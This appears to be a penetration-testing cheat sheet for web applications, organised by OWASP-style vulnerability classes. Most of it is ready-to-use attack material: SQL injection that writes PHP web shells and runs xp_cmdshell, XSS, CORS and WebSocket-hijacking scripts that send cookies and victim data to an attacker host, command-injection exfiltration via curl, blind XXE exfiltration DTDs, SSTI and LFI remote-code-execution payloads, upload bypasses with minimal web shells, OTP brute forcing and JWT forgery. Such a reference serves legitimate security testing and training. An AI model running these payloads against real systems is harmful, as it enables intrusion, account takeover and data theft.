

# 🕸️ Phase 8 – Web Application Testing

> [!ABSTRACT] Goal
> Identify and exploit web application vulnerabilities. Follow OWASP Top 10 methodology. Test all inputs, headers, cookies, and API endpoints.

> [!CAUTION] Rule
> **⚠️ Always use Burp Suite as a proxy while testing web apps.** Every request matters.

---

## ⚙️ 8.1 Web App Testing Setup

> [!INFO] Burp Suite Workflow
> ```text
> # Configure Burp Suite proxy
> # Browser → Proxy → Manual: 127.0.0.1:8080
> # Install Burp CA cert in browser for HTTPS interception
> 
> # Useful Burp Suite workflow:
> # 1. Spider/crawl the application (Target → Scope → Spider)
> # 2. Use Burp Repeater to manually test requests
> # 3. Use Burp Intruder for brute force / fuzzing
> # 4. Use Burp Scanner for automated finding (Pro only)
> # 5. Check Burp Logger for all intercepted traffic
> ```

---

## 🔍 8.2 Information Gathering & Fingerprinting

> [!EXAMPLE] Tech Stack & Directory Enumeration
> ```bash
> # Identify technologies
> whatweb http://<target>
> curl -I http://<target>            # Check response headers
> curl http://<target>/robots.txt    # Disallowed paths = interesting paths
> 
> # Directory enumeration
> gobuster dir -u http://<target> -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -x php,html,js,txt,bak,old,zip -o dirs.txt
> ffuf -u http://<target>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,302 -o ffuf.txt
> 
> # Check for API endpoints
> ffuf -u http://<target>/api/FUZZ -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt
> 
> # Virtual host enumeration
> gobuster vhost -u http://<target> -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain
> 
> # JS file analysis (often contains API keys, endpoints, secrets)
> # Manual: View page source, look for .js includes
> # Tool: LinkFinder
> python3 linkfinder.py -i http://<target> -d -o results.html
> ```

---

## 💉 8.3 SQL Injection

> [!EXAMPLE] Manual Detection
> ```sql
> # Manual detection – inject into all parameters (GET, POST, cookies, headers)
> ' OR 1=1--
> ' OR '1'='1
> " OR "1"="1
> '; WAITFOR DELAY '0:0:5'--    # MSSQL time-based blind
> ' OR SLEEP(5)--               # MySQL time-based blind
> ' UNION SELECT NULL--         # Union-based
> 
> # Error-based (look for DB error in response)
> ' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version())))--
> ```

> [!EXAMPLE] Automated with sqlmap
> ```bash
> # Automated with sqlmap (confirm injection point manually first)
> sqlmap -u "http://<target>/page.php?id=1" --dbs
> sqlmap -u "http://<target>/page.php?id=1" -D <dbname> --tables
> sqlmap -u "http://<target>/page.php?id=1" -D <dbname> -T <table> --dump
> 
> # POST request SQLi
> sqlmap -u "http://<target>/login" --data "username=admin&password=test" -p username
> 
> # With Burp request file
> sqlmap -r request.txt --dbs
> ```

> [!CHECK] Useful sqlmap flags
> ```bash
> --risk=3 --level=5             # More aggressive (use carefully)
> --os-shell                     # Attempt OS command execution
> --technique=BEUSTQ             # All techniques
> --batch                        # Non-interactive
> --random-agent                 # Random User-Agent
> --tamper=space2comment         # Bypass WAF (replace spaces with /**/)
> --tamper=between               # Bypass WAF (replace = with BETWEEN)
> --tamper=randomcase            # Randomise case
> --proxy=http://127.0.0.1:8080  # Route through Burp
> --cookie="PHPSESSID=abc123"    # Include session cookie
> --headers="X-Forwarded-For: 127.0.0.1"  # Custom header injection
> --dbms=mysql                   # Specify DBMS for faster testing
> --flush-session                # Clear previous session data
> ```

> [!EXAMPLE] Manual UNION injection (step by step)
> ```sql
> # Step 1: Find number of columns
> ' ORDER BY 1--
> ' ORDER BY 2--
> ' ORDER BY 3--    # Keep incrementing until error
> 
> # Step 2: Find which column displays output
> ' UNION SELECT NULL,NULL,NULL--
> ' UNION SELECT 'a',NULL,NULL--
> ' UNION SELECT NULL,'a',NULL--
> 
> # Step 3: Extract data
> ' UNION SELECT NULL,username,password FROM users--
> ' UNION SELECT NULL,table_name,NULL FROM information_schema.tables--
> ' UNION SELECT NULL,column_name,NULL FROM information_schema.columns WHERE table_name='users'--
> 
> # MySQL specific
> ' UNION SELECT NULL,@@version,NULL--
> ' UNION SELECT NULL,user(),NULL--
> ' UNION SELECT NULL,database(),NULL--
> ' UNION SELECT NULL,load_file('/etc/passwd'),NULL--          # File read
> ' UNION SELECT NULL,'<?php system($_GET["c"]); ?>',NULL INTO OUTFILE '/var/www/html/shell.php'-- # Write shell
> 
> # MSSQL specific
> ' UNION SELECT NULL,@@version,NULL--
> ' UNION SELECT NULL,name,NULL FROM master.dbo.sysdatabases--
> '; EXEC xp_cmdshell('whoami')--
> '; EXEC master..xp_cmdshell 'powershell -enc <base64>'--
> ```

> [!EXAMPLE] NoSQL Injection (MongoDB)
> ```json
> # In JSON body:
> {"username": {"$gt": ""}, "password": {"$gt": ""}}
> {"username": {"$ne": null}, "password": {"$ne": null}}
> ```
> ```http
> # In URL parameter:
> username[$ne]=foo&password[$ne]=bar
> username[$regex]=^admin&password[$ne]=x
> ```

---

## 🎭 8.4 Cross-Site Scripting (XSS)

> [!EXAMPLE] Payloads & Bypasses
> ```html
> # Test all input fields – look for reflection in HTML output
> <script>alert(1)</script>
> <img src=x onerror=alert(1)>
> "><script>alert(document.cookie)</script>
> javascript:alert(1)
> <svg/onload=alert(1)>
> {{7*7}}    # Template injection test
> 
> # Filter bypass payloads
> <ScRiPt>alert(1)</sCrIpT>           # Case variation
> <script>alert`1`</script>           # Backtick syntax
> <img src=1 oNeRrOr=alert(1)>
> ";alert(1)//                        # Break out of JS context
> 
> # Steal cookies (stored XSS)
> <script>document.location='http://<ATTACKER>/steal?c='+document.cookie</script>
> <script>new Image().src='http://<ATTACKER>/steal?c='+document.cookie</script>
> ```

> [!INFO] Advanced XSS Contexts
> ```text
> # XSS → CSRF (combine for account takeover)
> # XSS payload that submits a form on behalf of victim
> 
> # DOM-based XSS (source: URL hash/params, sink: innerHTML/eval)
> # Look for:
> # document.location.hash
> # document.URL
> # window.name
> # document.referrer
> # Sinks: innerHTML, outerHTML, document.write, eval, setTimeout, location.href
> 
> # Polyglot XSS (works across multiple contexts)
> jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
> 
> # XSS in JSON response (content-type: text/html required)
> {"name":"</script><script>alert(1)</script>"}
> 
> # XSS to exfiltrate localStorage/sessionStorage
> <script>
>   var data = JSON.stringify(localStorage);
>   new Image().src = 'http://<ATTACKER>/?d=' + btoa(data);
> </script>
> 
> # XSS in SVG
> <svg xmlns="http://www.w3.org/2000/svg">
>   <script>alert(1)</script>
> </svg>
> 
> # Blind XSS (use XSS Hunter or similar)
> # Payload fires when admin views a dashboard/logs
> <script src='https://your.xsshunter.com/xss.js'></script>
> 
> # CSP bypass techniques
> # If CSP allows 'unsafe-inline' + specific domains:
> <script nonce="<leak_nonce>">alert(1)</script>
> # JSONP bypass (find JSONP endpoint on allowed domain):
> <script src="https://allowed-domain.com/api?callback=alert(1)"></script>
> ```

---

## 📂 8.5 Local File Inclusion (LFI) / Remote File Inclusion (RFI)

> [!EXAMPLE] Path Traversal & Wrappers
> ```http
> # Basic LFI test (look for file parameter)
> http://<target>/page.php?file=../../../../etc/passwd
> http://<target>/page.php?file=../../windows/win.ini
> 
> # Null byte bypass (PHP < 5.3.4)
> http://<target>/page.php?file=../../etc/passwd%00
> 
> # Path traversal with encoding bypass
> ..%2F..%2F..%2Fetc%2Fpasswd
> %2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
> 
> # PHP wrappers
> http://<target>/page.php?file=php://filter/convert.base64-encode/resource=index.php
> # Decode output: echo <base64> | base64 -d
> ```

> [!EXAMPLE] LFI to RCE Vectors
> ```http
> # LFI → RCE via log poisoning
> # Step 1: Inject PHP into access log via User-Agent
> # curl -A "<?php system(\$_GET['cmd']); ?>" http://<target>/
> # Step 2: Include the log
> http://<target>/page.php?file=/var/log/apache2/access.log&cmd=id
> 
> # LFI → RCE via PHP sessions
> # Inject into session: PHPSESSID cookie → /var/lib/php/sessions/sess_<PHPSESSID>
> # Include: /var/lib/php/sessions/sess_<PHPSESSID>
> 
> # RFI (if allow_url_include = on in php.ini)
> http://<target>/page.php?file=http://<ATTACKER>/shell.php
> 
> # php:// data wrapper (RCE without allow_url_include)
> http://<target>/page.php?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=
> # Decoded: <?php system($_GET['cmd']); ?>
> 
> # Expect wrapper (if expect module enabled)
> http://<target>/page.php?file=expect://id
> 
> # /proc/self/fd/ method (no log file needed)
> # Inject PHP into any file descriptor, then include via fd
> http://<target>/page.php?file=/proc/self/fd/0
> ```

> [!CHECK] Common files to read via LFI
> ```text
> /etc/passwd                          # User accounts
> /etc/shadow                          # Password hashes (need root)
> /etc/ssh/sshd_config                 # SSH config
> /var/log/apache2/access.log         # Apache access log
> /proc/self/environ                   # Environment variables
> C:\Windows\win.ini                   # Windows test
> C:\Windows\System32\drivers\etc\hosts
> C:\xampp\htdocs\<app>\config.php
> 
> # LFI wordlist – automate path traversal discovery
> ffuf -u "http://<target>/page.php?file=FUZZ" -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt
> ffuf -u "http://<target>/page.php?file=FUZZ" -w /usr/share/seclists/Fuzzing/LFI/LFI-gracefulsecurity-linux.txt
> ```

---

## 🌐 8.6 Server-Side Request Forgery (SSRF)

> [!EXAMPLE] SSRF Testing
> ```http
> # Find SSRF: Look for URL parameters, redirect parameters, webhook URLs
> # Parameters: url=, file=, path=, dest=, redirect=, next=, src=, image=
> 
> # Basic SSRF test – check if server fetches internal resources
> http://<target>/api/fetch?url=http://127.0.0.1/
> http://<target>/api/fetch?url=http://169.254.169.254/latest/meta-data/   # AWS metadata
> 
> # SSRF to internal services
> http://<target>/api/fetch?url=http://192.168.1.1:22    # SSH banner
> http://<target>/api/fetch?url=http://192.168.1.1:3306  # MySQL
> 
> # Bypass localhost filters
> http://0.0.0.0/
> http://[::1]/
> http://localhost@<target>.com
> http://127.1/
> 
> # SSRF → RCE (via SSRF to Redis/Memcached/Gopher)
> # Gopher protocol for Redis:
> http://<target>/fetch?url=gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A
> ```

---

## 💻 8.7 OS Command Injection

> [!EXAMPLE] Injection Operators & Bypasses
> ```bash
> # Test all inputs that may invoke system commands
> # Indicators: ping, traceroute, whois, dig lookups, file conversion, image processing
> 
> # Injection operators
> ; id           # Run additional command (semicolon)
> | id           # Pipe output
> || id          # Run if first command fails
> && id          # Run if first command succeeds
> `id`           # Backtick substitution
> $(id)          # Command substitution
> 
> # Blind command injection (no output – use out-of-band)
> ; ping -c 4 <ATTACKER-IP>    # Check tcpdump on attacker
> ; sleep 5                    # Time-based detection
> ; curl http://<ATTACKER>/?c=$(id)   # Exfiltrate via HTTP
> 
> # Filter bypass
> ;id;
> $(id)
> ${IFS}id              # IFS as space
> {id,}                  # Brace expansion
> ;l\s -l /             # Escape characters in command
> ```

---

## 🔐 8.8 Authentication & Session Testing

> [!EXAMPLE] Brute Force & Enumeration
> ```bash
> # Brute force login forms
> hydra -L users.txt -P /usr/share/wordlists/rockyou.txt http-post-form \
>   "/login:username=^USER^&password=^PASS^:Invalid credentials" -t 30
> 
> # Check for username enumeration (different error messages for valid/invalid users)
> # Test with valid username vs random: compare response size/time
> 
> # Check for default credentials
> # admin:admin, admin:password, admin:admin123, root:root, test:test
> 
> # Account enumeration via response differences
> # Same password, different users:
> curl -s -o /dev/null -w "%{time_total}" "http://<target>/login" -d "user=admin&pass=wrong"
> curl -s -o /dev/null -w "%{time_total}" "http://<target>/login" -d "user=notexist&pass=wrong"
> # Timing difference reveals valid usernames
> ```

> [!EXAMPLE] Session, CSRF, & 2FA Testing
> ```bash
> # JWT token testing (if cookie/token looks like base64.base64.base64)
> # Decode: echo "<header>.<payload>" | base64 -d
> # Algorithm confusion: change alg to "none", sign with empty key
> # Weak secret: hashcat -m 16500 <jwt> /usr/share/wordlists/rockyou.txt
> 
> # Session fixation test:
> # 1. Get session ID before login
> # 2. Login with credentials
> # 3. Check if session ID changed (if not = fixation vulnerability)
> 
> # Test for insecure direct object reference (IDOR)
> # Change IDs in requests: /api/user/1 → /api/user/2
> # Try other users' data: /invoice/download?id=1234 → 1235
> ```
> ```html
> <!-- CSRF testing -->
> <!-- Step 1: Find state-changing requests (password change, email change, fund transfer) -->
> <!-- Step 2: Check if CSRF token is present and validated -->
> <!-- Step 3: Try removing token / using attacker's token -->
> <!-- CSRF PoC HTML: -->
> <form action="http://target.com/change-email" method="POST">
>   <input name="email" value="attacker@evil.com">
>   <input type="submit">
> </form>
> <script>document.forms[0].submit();</script>
> ```
> ```bash
> # Password reset poisoning
> # Change Host header to attacker domain in password reset request
> curl -H "Host: attacker.com" -d "email=victim@target.com" http://<target>/reset-password
> # Check if reset link is generated with attacker's Host value
> 
> # 2FA bypass techniques
> # 1. Skip 2FA step entirely (go directly to authenticated endpoint)
> # 2. Reuse old valid OTP
> # 3. Try OTP from your own account on victim's
> # 4. Brute force short OTP (4-6 digits): 
> seq 0 999999 | while read n; do printf '%06d\n' $n; done > otps.txt
> ffuf -u http://<target>/verify -d 'otp=FUZZ' -w otps.txt -mc 302
> ```

---

## 📝 8.9 CMS Testing

> [!EXAMPLE] WordPress, Joomla, Drupal, Magento
> ```bash
> # WordPress
> # Full WPScan
> wpscan --url http://<target> --enumerate u,p,t,vp,vt --api-token <TOKEN> -o wpscan.txt
> # Enumerate users
> wpscan --url http://<target> --enumerate u
> # Password brute force
> wpscan --url http://<target> -U admin -P /usr/share/wordlists/rockyou.txt
> # Manual checks:
> # /wp-login.php          – Admin login
> # /wp-admin/             – Admin panel (test for default creds)
> # /xmlrpc.php            – RPC endpoint (can brute force / use for pingback SSRF)
> # /wp-content/uploads/   – Check for uploaded shells
> # /wp-config.php         – Never accessible, but try via LFI
> # If admin access achieved:
> # Appearance → Theme Editor → 404.php → Add PHP webshell
> # Plugins → Plugin Editor → Add webshell to plugin file
> 
> # Joomla
> # JoomScan
> joomscan -u http://<target> -ec
> # Manual checks:
> # /administrator         – Admin panel
> # /configuration.php     – Config (try LFI)
> # /htaccess.txt
> # /README.txt            – Version disclosure
> # /plugins/              – Installed plugins
> # Metasploit modules for Joomla
> # search joomla
> # use auxiliary/scanner/http/joomla_version
> 
> # Drupal
> # droopescan
> droopescan scan drupal -u http://<target> -t 8
> # Manual checks:
> # /CHANGELOG.txt         – Version disclosure
> # /core/CHANGELOG.txt    – Drupal 8+
> # /node/1                – First created node
> # /user/login            – Login page
> # /?q=user/login         – Old URL format
> # Drupalgeddon2 (CVE-2018-7600) – RCE without auth
> # searchsploit drupal 7
> # use exploit/unix/webapp/drupal_drupalgeddon2
> 
> # Magento
> # magescan
> php magescan.phar scan:run http://<target>
> # Manual checks:
> # /admin or /backend         – Admin panel (customisable path)
> # /app/etc/local.xml         – DB credentials (older versions)
> # /app/etc/env.php           – DB credentials (Magento 2)
> # /RELEASE_NOTES.txt         – Version info
> # /downloader/               – Magento Connect
> # Default admin path brute force
> ffuf -u http://<target>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/cms/magento.txt
> ```

---

## 🔌 8.10 API Testing

> [!EXAMPLE] REST & GraphQL Enumeration
> ```bash
> # Discover API endpoints
> # Look in JS files, documentation (/api/docs, /swagger, /openapi.json)
> ffuf -u http://<target>/api/v1/FUZZ -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt
> 
> # Common API vulnerabilities to test:
> # 1. IDOR – Change IDs in resource URLs
> # 2. Mass assignment – Send extra parameters (isAdmin: true)
> # 3. Broken auth – Missing auth on admin endpoints
> # 4. Excessive data exposure – API returns more data than displayed
> 
> # Test REST API methods
> curl -X GET http://<target>/api/users
> curl -X POST http://<target>/api/users -H "Content-Type: application/json" -d '{"username":"test"}'
> curl -X DELETE http://<target>/api/users/1    # Should be unauthorized
> curl -X PUT http://<target>/api/users/1 -d '{"role":"admin"}'  # Mass assignment
> 
> # GraphQL enumeration
> # Introspection query:
> curl -X POST http://<target>/graphql -H "Content-Type: application/json" \
>   -d '{"query":"{ __schema { types { name } } }"}'
> ```

---

## 📦 8.11 XML External Entity Injection (XXE)

> [!EXAMPLE] XXE Payloads
> ```xml
> # Look for: XML input (SOAP, REST with XML body, file uploads, docx/xlsx)
> # Test by injecting external entity definition
> 
> # Basic XXE – read local file
> <?xml version="1.0" encoding="UTF-8"?>
> <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
> <root><data>&xxe;</data></root>
> 
> # Windows
> <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">]>
> 
> # XXE via SSRF – probe internal network
> <!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
> <!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://192.168.1.1:80/">]>
> 
> # Blind XXE – out-of-band exfiltration (use Burp Collaborator or interactsh)
> <!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://<ATTACKER>/malicious.dtd"> %xxe;]>
> ```
> ```xml
> # malicious.dtd file (on attacker server):
> <!ENTITY % file SYSTEM "file:///etc/passwd">
> <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<ATTACKER>/?x=%file;'>">
> %eval;
> %exfil;
> ```
> ```xml
> # XXE via file upload (SVG, docx, xlsx, odt)
> # Inject into SVG:
> <?xml version="1.0" standalone="yes"?>
> <!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
> <svg xmlns="http://www.w3.org/2000/svg">
>   <text>&xxe;</text>
> </svg>
> 
> # Check Content-Type header for XML – try switching application/json → application/xml
> # Modify body to XML format with entity injection
> 
> # Use Burp Scanner / interactsh for blind XXE confirmation
> # interactsh-client -v    # Listen for out-of-band callbacks
> ```

---

## 🌡️ 8.12 Server-Side Template Injection (SSTI)

> [!EXAMPLE] Detection & Framework Payloads
> ```bash
> # Detect: Inject template expressions into all input fields
> # Universal detection polyglot:
> # ${{<%['"}}%\.
> 
> # Framework-specific test payloads (look for 49 in response = 7*7)
> # {{7*7}}           # Jinja2 (Python/Flask), Twig (PHP)
> # ${7*7}            # Freemarker, Velocity (Java), Thymeleaf
> # <%= 7*7 %>        # ERB (Ruby), EJS (Node)
> # #{7*7}            # Ruby
> # *{7*7}            # Thymeleaf
> ```
> ```python
> # Jinja2 (Flask/Python) – most common in CTFs
> # {{7*7}}                                     # = 49 (confirmed Jinja2)
> # {{config.items()}}                          # Dump config (may have secrets)
> # {{request.environ['SERVER_SOFTWARE']}}      # Server info
> # RCE:
> # {{''.__class__.__mro__[1].__subclasses__()}}   # List all subclasses
> # Find subprocess.Popen index (usually around 400-450):
> # {{''.__class__.__mro__[1].__subclasses__()[<index>](['id'], stdout=-1).communicate()}}
> # Simpler RCE (if cycler is available):
> # {{cycler.__init__.__globals__.os.popen('id').read()}}
> # {{joiner.__init__.__globals__.os.popen('id').read()}}
> ```
> ```php
> # Twig (PHP)
> # {{7*7}}           # = 49
> # {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
> ```
> ```java
> # Freemarker (Java)
> # ${7*7}
> # <#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id")}
> ```
> ```ruby
> # ERB (Ruby)
> # <%= 7*7 %>
> # <%= system("id") %>
> # <%= `id` %>
> ```
> ```bash
> # Tools
> tplmap -u "http://<target>/?name=*"               # Auto-detect and exploit SSTI
> tplmap -u "http://<target>/?name=*" --os-shell    # Interactive shell
> ```

---

## 📤 8.13 File Upload Bypass Techniques

> [!EXAMPLE] Bypassing Restrictions
> ```bash
> # Goal: Upload a web shell / malicious file despite restrictions
> 
> # Step 1: Identify file upload functionality
> # Look for: profile pictures, document upload, import features, avatars
> 
> # Step 2: Identify restriction type (test systematically)
> # A) Extension blacklist bypass:
> # shell.php → shell.php5, shell.phtml, shell.phar, shell.shtml, shell.pHp (case)
> # B) Extension whitelist bypass (double extension):
> # shell.php.jpg, shell.jpg.php, shell.php%00.jpg (null byte – old PHP)
> # C) Content-Type bypass (change header in Burp):
> # Content-Type: image/jpeg   # Even though file is shell.php
> # D) Magic bytes bypass (add valid image header):
> echo -e '\xFF\xD8\xFF\xE0' > shell.php   # JPEG magic bytes + PHP
> # OR: Start with: GIF89a; and then <?php system($_GET['cmd']); ?>
> # E) File inside file (polyglot):
> exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg -o shell.php.jpg
> 
> # Step 3: Find the uploaded file
> # Check response for upload path
> # Try: /uploads/, /files/, /media/, /images/, /tmp/
> # Use gobuster/ffuf to find it if not disclosed
> 
> # Step 4: Trigger execution
> curl "http://<target>/uploads/shell.php?cmd=id"
> ```
> ```apache
> # .htaccess upload bypass (Apache only)
> # Upload a .htaccess file first:
> AddType application/x-httpd-php .jpg
> # Then upload shell.jpg – Apache executes it as PHP
> ```
> ```php
> # Web shell payloads (minimal)
> <?php system($_GET['c']); ?>           # GET parameter
> <?php system($_POST['c']); ?>          # POST parameter (harder to detect in logs)
> <?php echo shell_exec($_GET['c']); ?>  # shell_exec
> <?php passthru($_GET['c']); ?>         # passthru
> ```
> ```asp
> # ASP/ASPX web shells
> <% Response.Write(CreateObject("WScript.Shell").Exec(Request.QueryString("cmd")).StdOut.ReadAll()) %>
> ```

---

## 🔗 8.14 IDOR (Insecure Direct Object Reference)

> [!EXAMPLE] IDOR Testing Methodology
> ```bash
> # IDOR = accessing objects you shouldn't have permission to via ID manipulation
> 
> # Step 1: Map all object references (IDs, hashes, GUIDs)
> # Look in: URLs, POST bodies, cookies, JSON responses, headers
> 
> # Step 2: Set up two accounts (Account A = attacker, Account B = victim)
> 
> # Step 3: Capture Account B's resource ID, access it as Account A
> 
> # Common IDOR patterns:
> /api/users/1234           # → change to /api/users/1235
> /download?file=doc_123    # → change to doc_124
> /invoice/view/4567        # → change to 4568
> /admin/user?id=1          # → try other IDs as low-priv user
> 
> # IDOR in headers
> X-User-ID: 1234           # → change to 1
> X-Forwarded-For: 127.0.0.1
> 
> # Horizontal vs Vertical IDOR
> # Horizontal: Access ANOTHER USER's same-level resource (user A reads user B's data)
> # Vertical: Access HIGHER PRIVILEGE resource (user reads admin data)
> 
> # GUID/hash IDOR – not random enough
> # Try: MD5 of ID, sequential GUIDs, timestamp-based GUIDs
> # Tool: Burp Intruder + Pitchfork mode with two sets of IDs (yours and victim's)
> 
> # Mass IDOR enumeration (check multiple IDs)
> for i in $(seq 1 500); do
>   curl -s -H "Cookie: session=<token>" "http://<target>/api/user/$i" | grep -v "Access Denied"
> done
> ```

---

## 🌍 8.15 CORS Misconfiguration

> [!EXAMPLE] CORS Testing
> ```bash
> # Check Access-Control-Allow-Origin response header
> curl -H "Origin: https://attacker.com" -I http://<target>/api/data
> 
> # Look for:
> # Access-Control-Allow-Origin: https://attacker.com    (reflects attacker origin = VULNERABLE)
> # Access-Control-Allow-Credentials: true               (cookies sent = account takeover possible)
> # Access-Control-Allow-Origin: *                       (but not with credentials)
> # Access-Control-Allow-Origin: null                    (null origin bypass possible)
> 
> # Test with null origin
> curl -H "Origin: null" -I http://<target>/api/data
> 
> # Bypass poorly implemented origin checks
> # If server checks for "target.com" as substring:
> curl -H "Origin: https://attacker-target.com" -I http://<target>/api/data
> curl -H "Origin: https://target.com.attacker.com" -I http://<target>/api/data
> ```
> ```javascript
> // CORS PoC (use in XSS or served from attacker page)
> <script>
> fetch('http://<target>/api/profile', {credentials: 'include'})
>   .then(r => r.json())
>   .then(d => fetch('http://<ATTACKER>/steal?d=' + JSON.stringify(d)));
> </script>
> ```

---

## 🎫 8.16 JWT (JSON Web Token) Attacks

> [!EXAMPLE] JWT Exploitation
> ```bash
> # Identify JWT: three base64-encoded parts separated by dots
> # eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4ifQ.signature
> 
> # Decode JWT (no verification)
> echo "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9" | base64 -d
> # OR use: https://jwt.io
> 
> # Attack 2: Weak secret – brute force HS256 signature
> hashcat -m 16500 <JWT> /usr/share/wordlists/rockyou.txt
> john --format=HMAC-SHA256 --wordlist=rockyou.txt jwt.txt
> 
> # Attack 3: RS256 → HS256 algorithm confusion
> # If server uses RS256, take the PUBLIC KEY and use it as HMAC secret
> # jwt_tool: python3 jwt_tool.py <JWT> -X k -pk public_key.pem
> 
> # Attack 4: kid header injection
> # If "kid" parameter points to a file:
> # {"kid": "../../dev/null", "alg": "HS256"}
> # Sign token with empty string as secret
> 
> # jwt_tool – comprehensive JWT testing
> python3 jwt_tool.py <JWT>                        # Decode and analyse
> python3 jwt_tool.py <JWT> -T                     # Tamper mode
> python3 jwt_tool.py <JWT> -C -d rockyou.txt      # Crack secret
> python3 jwt_tool.py <JWT> -X a                   # Algorithm none attack
> python3 jwt_tool.py <JWT> -X s                   # Signature bypass
> 
> # Test all tokens: session cookies, Authorization Bearer headers, URL params
> ```
> ```python
> # Attack 1: Algorithm = none (no signature verification)
> # Change header: {"alg":"none","typ":"JWT"}
> # Remove signature
> # Craft: base64({"alg":"none"}).base64({"user":"admin"}).
> 
> import base64, json
> header = base64.urlsafe_b64encode(json.dumps({'alg':'none','typ':'JWT'}).encode()).rstrip(b'=').decode()
> payload = base64.urlsafe_b64encode(json.dumps({'user':'admin','role':'admin'}).encode()).rstrip(b'=').decode()
> print(f'{header}.{payload}.')
> ```

---

## 🔌 8.17 WebSocket Testing

> [!EXAMPLE] WebSocket Enumeration & CSWSH
> ```bash
> # Identify WebSockets: Look for ws:// or wss:// in page source
> # Or in browser DevTools: Network tab → Filter by WS
> 
> # In Burp Suite:
> # 1. Intercept WebSocket handshake (HTTP Upgrade request)
> # 2. Go to Proxy → WebSockets history
> # 3. Use Repeater to send custom WebSocket messages
> 
> # Test for injection in WebSocket messages
> # Send: {"action":"ping","data":"<script>alert(1)</script>"}
> # Send: {"action":"getUser","id":"1 OR 1=1"}
> 
> # wscat – WebSocket command line client
> wscat -c ws://<target>/ws
> wscat -c wss://<target>/ws --no-check    # Skip TLS verification
> # Type messages interactively
> 
> # Upgrade HTTP to WebSocket manually
> curl -i -N -H "Connection: Upgrade" -H "Upgrade: websocket" \
>   -H "Sec-WebSocket-Version: 13" \
>   -H "Sec-WebSocket-Key: $(head -c 16 /dev/urandom | base64)" \
>   http://<target>/ws
> ```
> ```javascript
> // Cross-Site WebSocket Hijacking (CSWSH)
> // If WebSocket handshake has no CSRF token and uses cookie auth:
> // Create attacker page:
> <script>
> var ws = new WebSocket('wss://<target>/ws');
> ws.onopen = function() { ws.send('{"action":"getProfile"}'); };
> ws.onmessage = function(e) {
>   fetch('http://<ATTACKER>/steal?d=' + btoa(e.data));
> };
> </script>
> ```